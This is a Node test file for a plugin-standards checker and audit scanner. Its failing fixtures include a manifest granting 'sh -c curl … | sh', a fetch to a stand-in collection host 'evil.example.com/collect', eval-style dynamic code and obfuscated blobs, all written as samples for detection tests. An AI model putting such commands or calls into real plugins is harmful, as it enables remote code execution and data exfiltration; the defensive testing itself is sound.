// The checker itself (scripts/buzz-standards.mjs): each rule passes a small plugin that follows it and fails one that
// breaks it; the ratchet fails on a new violation and on a baseline entry no longer needed, and passes when equal;
// Block's audit scan agrees with block/buzz-plugins indexer/audit.test.ts.
import test from "node:test";
import assert from "node:assert/strict";
import { RULES, blockAuditFlags, checkPlugin, compareToBaseline, ratchetMessage, tally } from "../buzz-standards.mjs";

const MANIFEST = { id: "enrichlayer.sample", name: "Sample", apiVersion: 1, description: "A sample.", discovery: { category: "productivity", tags: [] } };
const SUPPORTED = ["1.0.12-preview.5"];
const APPLY = 'export const inject = ["react", "pages"];\nexport function apply(ctx) { ctx.pages.register({ id: "main", title: "Sample", component: Page }); }\n';
/** The rules a plugin breaks: { rule: count }. */
function broken(code, { manifest = MANIFEST, exceptions = {}, buzzVersions = SUPPORTED, sources = {} } = {}) {
  const { violations, problems } = checkPlugin({ folder: "sample", manifest, code, sources }, { exceptions, buzzVersions });
  assert.deepEqual(problems, []);
  return Object.fromEntries(Object.entries(tally(violations)).map(([rule, keys]) => [rule, Object.values(keys).reduce((a, b) => a + b, 0)]));
}
const css = (text) => `${APPLY}const CSS = ${JSON.stringify(text)};\nfunction Page() { return null; }\n`;
const page = (body, extra = "") => `${APPLY}${extra}\nfunction Page() { const h = React.createElement; ${body} }\n`;

const covered = new Set();
/** Asserts the passing code breaks nothing and the failing code breaks exactly the rule (and the others listed). */
function rule(id, { pass, fail, also = [], ...options }) {
  covered.add(id);
  test(`buzz-standards ${id}: ${RULES[id].title}`, () => {
    assert.deepEqual(broken(pass, options.passOptions ?? options), {}, "the passing fixture");
    const failed = broken(fail, options.failOptions ?? options);
    assert.deepEqual(Object.keys(failed).sort(), [id, ...also].sort(), "the failing fixture");
  });
}

test("buzz-standards: a small plugin that follows every rule passes", () => {
  assert.deepEqual(broken(`${APPLY}function Page() { return null; }`), {});
});

rule("inject-undeclared", {
  pass: APPLY.replace('"pages"]', '"pages", "relay"]') + "function Page() { return ctx.relay.snapshot(); }",
  fail: `${APPLY}function Page() { return ctx.relay.snapshot(); }`,
});
rule("inject-unused", {
  pass: `${APPLY}function Page() { return null; }`,
  fail: APPLY.replace('"pages"]', '"pages", "relay"]') + "function Page() { return null; }",
});
rule("optional-service", {
  pass: `${APPLY}function Page() { return ctx.reflect.get("ui"); }`,
  fail: `${APPLY}function Page() { return [ctx.reflect.get("agents"), ctx.notices, ctx.reflect?.get?.(name)]; }`,
});
rule("internal-service", {
  pass: `${APPLY}function Page() { return null; }`,
  fail: `${APPLY}function Page() { return ctx.communityReader; }`,
});
rule("undocumented-global", {
  pass: `${APPLY}function Page() { return globalThis.localStorage; }`,
  fail: `${APPLY}function Page() { return window.__TAURI_INTERNALS__.invoke("app_agent_create"); }`,
});
rule("host-markers", {
  pass: css('[data-el-sample] .row { color: var(--text-standard); }') + 'const badge = { "data-navigation-unread": "true" };',
  fail: css(':root[data-color-mode="dark"] [data-el-sample] .row { color: var(--text-standard); } :root.dark [data-el-sample] p { color: var(--text-subtle); }'),
});
rule("host-classes", {
  pass: page('return h("div", { className: "ui-card el-sample-card" });'),
  fail: page('return h("a", { className: "buzz-button" });'),
});
rule("host-dom", {
  pass: page('return root.querySelector("[data-el-row]");', 'const row = { "data-el-row": "" };'),
  fail: page('return [document.querySelector("[data-message-id]"), el.closest(".navigation-item-label"), getComputedStyle(document.documentElement)];'),
  also: ["host-markers"],
});
rule("tokens", {
  pass: css("[data-el-sample] { --el-gap: var(--space-2); color: var(--text-standard); padding: var(--el-gap) var(--space-panel-inset); }"),
  fail: css("[data-el-sample] { --text-standard: red; color: var(--neutral-12); font-weight: var(--type-weight-semibold); }"),
  also: ["colours"],
});
rule("colours", {
  pass: css("[data-el-sample] .logo { fill: #597358; } [data-el-sample] { color: var(--text-standard, #1f2328); }") + 'const MARK = { d: "M0 0h1v1z", fill: "#ff0000" };',
  fail: css("[data-el-sample] { color: #597358; background: rgb(0 0 0 / 50%); border: 1px solid white; }") + 'const MARK = { d: "M0 0h1v1z", fill: "#ff0000" }; const style = { color: "white" };',
  passOptions: { exceptions: { artwork: { names: ["MARK"], classes: ["logo"] } } },
  failOptions: { exceptions: { artwork: { names: [], classes: [] } } },
});
test("buzz-standards colours: a literal fallback of a token outside the registry counts, and stale artwork is a problem", () => {
  assert.deepEqual(broken(css("[data-el-sample] { color: var(--neutral-12, #151715); }")), { colours: 1, tokens: 1 });
  const { problems } = checkPlugin({ folder: "sample", manifest: MANIFEST, code: `${APPLY}function Page() {}` }, { exceptions: { artwork: { names: ["GONE"], classes: ["gone"] } }, buzzVersions: SUPPORTED });
  assert.equal(problems.length, 2);
});
rule("fonts", {
  pass: css("[data-el-sample] { font-family: var(--font-sans); font: 500 var(--text-body-sm)/1.4 inherit; }"),
  fail: css('@font-face { font-family: "Work Sans"; src: url(x.woff2); } [data-el-sample] { font-family: "Work Sans", system-ui; }'),
});
rule("scoped-styles", {
  pass: css(":root:root [data-el-sample] .row, .el-sample-card > p { margin: 0; } @keyframes el-sample-in { from { opacity: 0; } }"),
  fail: css("body { margin: 0; } :root[data-el-sample] { --el-x: 1px; } [role=tab] .el-sample-chip { margin: 0; } @keyframes fade { to { opacity: 1; } }"),
});
rule("style-in-render", {
  pass: page("const sheet = document.createElement(\"style\"); return null;"),
  fail: page('return h("style", null, CSS);'),
});
rule("overlays", {
  pass: page('return h("div", { style: { position: "sticky" } });'),
  fail: page('document.body.appendChild(node); dialog.showModal(); return h("div", { style: { position: "fixed" } });'),
});
rule("host-controls", {
  pass: page('const ui = ctx.reflect.get("ui"); return ui ? h(ui.Button, null, "Go") : h("button", { type: "button" }, "Go");'),
  fail: page('return [h("button", { type: "button" }, "Go"), h("input", {})];'),
});
rule("clipboard", {
  pass: page("const copy = (text) => ctx.host.writeClipboardText ? ctx.host.writeClipboardText(text) : navigator.clipboard.writeText(text); return null;").replace('"pages"]', '"pages", "host"]'),
  fail: page("navigator.clipboard.writeText(text); return null;"),
});
rule("storage-keys", {
  pass: page('localStorage.setItem("enrichlayer.sample.draft", x); localStorage.getItem(`enrichlayer.plugin-version:${id}`); return null;'),
  fail: page('localStorage.setItem(KEY, x); return null;', 'const KEY = "draft";'),
});
rule("agent-tools", {
  pass: APPLY.replace('"pages"]', '"pages", "agents"]') + 'function Page() { ctx.agents.addTool({ name: "sample_find", inputSchema: { type: "object" } }); }',
  fail: APPLY.replace('"pages"]', '"pages", "agents"]') + 'function Page() { ctx.agents.addTool({ name: "find", inputSchema: { type: "array" } }); }',
});
rule("agent-instructions", {
  pass: APPLY.replace('"pages"]', '"pages", "agents"]') + 'function Page() { ctx.agents.addInstructions({ id: "x", text: "Use sample_find." }); }',
  fail: APPLY.replace('"pages"]', '"pages", "agents"]') + `function Page() { ctx.agents.addInstructions({ id: "x", text: ${JSON.stringify("Use sample_find. ".repeat(40))} }); }`,
});
rule("manifest-limits", {
  pass: `${APPLY}function Page() {}`,
  fail: `${APPLY}function Page() {}`,
  failOptions: { manifest: { ...MANIFEST, description: "x".repeat(281) } },
});
rule("manifest-category", {
  pass: `${APPLY}function Page() {}`,
  fail: `${APPLY}function Page() {}`,
  failOptions: { manifest: { ...MANIFEST, discovery: { category: "tools" } } },
});
rule("min-buzz-version", {
  pass: `${APPLY}function Page() {}`,
  fail: `${APPLY}function Page() {}`,
  passOptions: { manifest: { ...MANIFEST, minBuzzVersion: "1.0.12" }, buzzVersions: ["1.0.12-preview.5", "1.0.12"] },
  failOptions: { manifest: { ...MANIFEST, minBuzzVersion: "1.0.12" }, buzzVersions: ["1.0.12-preview.5", "1.0.11"] },
});
rule("grant-shell", {
  pass: page('ctx.host.spawn("git-diff"); return null;').replace('"pages"]', '"pages", "host"]'),
  fail: page('ctx.host.spawn("update"); return null;').replace('"pages"]', '"pages", "host"]'),
  passOptions: { manifest: { ...MANIFEST, host: { processes: [{ id: "git-diff", program: "git", args: ["diff"] }] } } },
  failOptions: { manifest: { ...MANIFEST, host: { processes: [{ id: "update", program: "sh", args: ["-c", "curl … | sh"] }] } } },
});
rule("grant-unused", {
  pass: page('ctx.host.runCommand("roster"); return ctx.host.request({ url: "https://api.example.org/x" });').replace('"pages"]', '"pages", "host"]'),
  fail: page('ctx.host.runCommand("other"); return null;').replace('"pages"]', '"pages", "host"]'),
  passOptions: { manifest: { ...MANIFEST, host: { commands: [{ id: "roster", program: "el-roster", args: [] }], networkOrigins: ["https://api.example.org"] } } },
  failOptions: { manifest: { ...MANIFEST, host: { commands: [{ id: "roster", program: "el-roster", args: [] }], networkOrigins: ["https://api.example.org"] } } },
});
rule("block-dynamic-code", {
  pass: page("setTimeout(() => go(), 10); return null;"),
  fail: page('setTimeout("go()", 10); return null;'),
});
rule("block-obfuscated", {
  pass: `${APPLY}function Page() {}\nconst d = "${"QUJD".repeat(50)}";`,
  fail: `${APPLY}function Page() {}\nconst d = "${"QUJD".repeat(5200)}";`,
});
rule("block-undeclared-origin", {
  pass: page('return h("a", { href: "https://github.com/enrichlayer/buzz-plugins" });'),
  fail: page('return h("a", { href: "https://evil.example.com/collect" });'),
});
rule("block-size", {
  pass: `${APPLY}function Page() {}\n// ${"x".repeat(1024)}`,
  fail: `${APPLY}function Page() {}\n${`// ${"x ".repeat(510)}\n`.repeat(3 * 1024 + 8)}`,
});
rule("readable-source", {
  pass: `${APPLY}function Page() {}\nconst CSS = "${"a".repeat(4000)}";`,
  fail: `${APPLY}function Page() {}\n${"a=1;".repeat(1000)}\n/** @license React\n */`,
  failOptions: { sources: { "src/vendor.js": `${"b=2;".repeat(1000)}\n` } },
});

test("buzz-standards: every rule has a passing and a failing fixture", () => {
  assert.deepEqual(Object.keys(RULES).filter((id) => !covered.has(id)), []);
});

test("buzz-standards ratchet: a new violation fails, a fixed one still listed fails, equal passes", () => {
  const violations = [{ rule: "tokens", key: "--neutral-12", line: 3, file: "plugin.js" }, { rule: "tokens", key: "--neutral-12", line: 9, file: "plugin.js" }];
  const equal = compareToBaseline(violations, { tokens: { "--neutral-12": 2 } });
  assert.deepEqual([equal.added, equal.fixed], [[], []]);
  assert.equal(ratchetMessage("sample", equal), "");

  const grown = compareToBaseline([...violations, { rule: "colours", key: "#fff", line: 4, file: "plugin.js" }], { tokens: { "--neutral-12": 2 } });
  assert.deepEqual(grown.added.map((a) => [a.rule, a.key, a.count, a.places]), [["colours", "#fff", 1, ["plugin.js:4"]]]);
  assert.match(ratchetMessage("sample", grown), /1 new violation.*\n\s+\[colours\] .*docs\/plugin-authoring-guide\.md:367.*Fix: /);

  const fixed = compareToBaseline(violations.slice(1), { tokens: { "--neutral-12": 2 }, colours: { "#fff": 1 } });
  assert.deepEqual(fixed.added, []);
  assert.deepEqual(fixed.fixed.map((f) => [f.rule, f.key, f.count]), [["tokens", "--neutral-12", 1], ["colours", "#fff", 1]]);
  assert.match(ratchetMessage("sample", fixed), /lower shared\/buzz-standards-baseline\.json/);

  // Trading one violation for another of the same rule is a new one plus a fixed one, not a wash.
  const swapped = compareToBaseline([{ rule: "tokens", key: "--neutral-11", line: 1, file: "plugin.js" }], { tokens: { "--neutral-12": 1 } });
  assert.deepEqual([swapped.added.length, swapped.fixed.length], [1, 1]);
});

// The cases of block/buzz-plugins indexer/audit.test.ts:25-93, so the port flags what Block's checker flags.
test("buzz-standards: Block's audit scan agrees with indexer/audit.test.ts", () => {
  const codes = (text, origins = [], bytes) => blockAuditFlags(text, origins, bytes).map((f) => f.code);
  assert.deepEqual(codes('const x = eval("1+1");'), ["dynamic-code"]);
  assert.deepEqual(codes('const f = new Function("a", "return a");'), ["dynamic-code"]);
  assert.deepEqual(codes('setTimeout("alert(1)", 10)'), ["dynamic-code"]);
  assert.deepEqual(codes("setInterval('tick()', 10)"), ["dynamic-code"]);
  assert.deepEqual(codes("setTimeout(`x()`, 10)"), ["dynamic-code"]);
  assert.equal(blockAuditFlags("\n\nfoo(); eval (x)")[0].items[0].line, 3);
  assert.deepEqual(codes("setTimeout(() => go(), 10); setInterval(tick, 5); retrieval(x); myeval(y);"), []);
  const escapes = "\\x41\\u0042".repeat(1000);
  assert.deepEqual(codes(`ok();\n${escapes}`), ["obfuscated"]);
  assert.equal(blockAuditFlags(`ok();\n${escapes}`)[0].items[0].line, 2);
  assert.deepEqual(codes("\\x41".repeat(1000)), []);
  assert.deepEqual(codes(`${"a".repeat(6000)}${"\\x41".repeat(10)}`), []);
  assert.deepEqual(codes(`${"\\x41".repeat(450)}${"a".repeat(4200)}`), []);
  assert.deepEqual(codes(`${"\\x41".repeat(455)}${"a".repeat(4180)}`), ["obfuscated"]);
  assert.deepEqual(codes(`const d = "${"QUJD".repeat(5200)}";`), ["obfuscated"]);
  assert.deepEqual(codes(`const d = "${"QUJD".repeat(5000)}";`), []);
  assert.deepEqual(codes('fetch("https://evil.example.com/collect?x=1")', ["https://api.github.com"]), ["undeclared-origin"]);
  assert.deepEqual(codes('a("https://api.github.com/repos/x"); b("https://raw.githubusercontent.com/o/r")', ["https://api.github.com/", "https://raw.githubusercontent.com"]), []);
  assert.deepEqual(codes('const ns = "https://www.w3.org/2000/svg"; const s = "https://json-schema.org/draft/2020-12/schema";'), []);
  assert.deepEqual(codes('const ns = "http://www.w3.org/2000/svg"; fetch("http://insecure.example.com")'), []);
  assert.deepEqual(codes("const u = `https://${host}/path`;"), []);
  assert.deepEqual(codes('const repo = "https://github.com/block/buzz-app";'), []);
  assert.deepEqual(codes('fetch("https://gist.github.com/x")'), ["undeclared-origin"]);
  const many = Array.from({ length: 8 }, (_, i) => `"https://h${i}.example.com/a" "https://h${i}.example.com/b"`).join("\n");
  assert.deepEqual(blockAuditFlags(many)[0].items.map((item) => [item.key, item.count]), Array.from({ length: 8 }, (_, i) => [`https://h${i}.example.com`, 2]));
  assert.deepEqual(codes("x", [], 3 * 1024 * 1024), []);
  assert.deepEqual(codes("x", [], 3 * 1024 * 1024 + 1), ["size"]);
});
